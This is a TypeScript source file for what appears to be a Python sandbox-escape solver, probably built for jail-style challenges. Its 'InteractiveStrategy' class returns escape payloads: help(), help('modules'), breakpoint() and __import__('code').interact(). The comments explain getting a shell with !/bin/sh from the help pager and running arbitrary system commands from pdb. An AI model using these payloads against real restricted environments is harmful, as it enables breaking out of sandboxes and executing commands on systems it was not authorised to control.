import type { LimitationState } from '../../../types';
import type { ChainResult } from '../types';
import type { SolverStrategy } from './types';
import { chainToResult } from './types';

/**
 * Interactive strategy — provides payloads that open interactive sessions
 * (help pager, pdb debugger) which, when stdin is available, can be used
 * to escape restricted Python environments.
 *
 * This strategy only produces results when the `interactive` flag is set
 * in the limitations, indicating stdin is accessible to the attacker.
 *
 * Payloads:
 * - help() — opens Python help utility; from the pager (less) the user
 *   can type !/bin/sh to get a shell
 * - breakpoint() — opens pdb; from pdb the user can import os and
 *   execute arbitrary system commands
 */
export class InteractiveStrategy implements SolverStrategy {
  name = 'Interactive';
  description = 'Interactive session payloads (help pager, pdb) — requires stdin access';

  solve(_code: string, limitations: LimitationState): ChainResult[] {
    const results: ChainResult[] = [];

    // Only produce results when interactive mode is enabled
    // (stdin is available for pager/pdb interaction)
    const interactive = (limitations as LimitationState & { interactive?: boolean }).interactive ?? false;
    if (!interactive) {
      return results;
    }

    // Help pager escape: opens interactive help; from the less pager,
    // the user can execute shell commands with !/bin/sh
    results.push(chainToResult({
      payload: 'help()',
      technique: 'Interactive: help() pager escape',
    }));

    // breakpoint + pdb: opens the Python debugger; from pdb,
    // the user can execute arbitrary Python code
    results.push(chainToResult({
      payload: 'breakpoint()',
      technique: 'Interactive: breakpoint() pdb escape',
    }));

    // Long help() with a specific topic to ensure the pager is triggered
    // (help() with no arguments may not page on some Python versions)
    results.push(chainToResult({
      payload: "help('modules')",
      technique: 'Interactive: help(modules) pager escape',
    }));

    // code.interact() — opens a full interactive Python console directly,
    // bypassing the pager/pdb step. Shorter and more natural than help().
    results.push(chainToResult({
      payload: "__import__('code').interact()",
      technique: 'Interactive: code.interact() REPL',
    }));

    return results;
  }
}
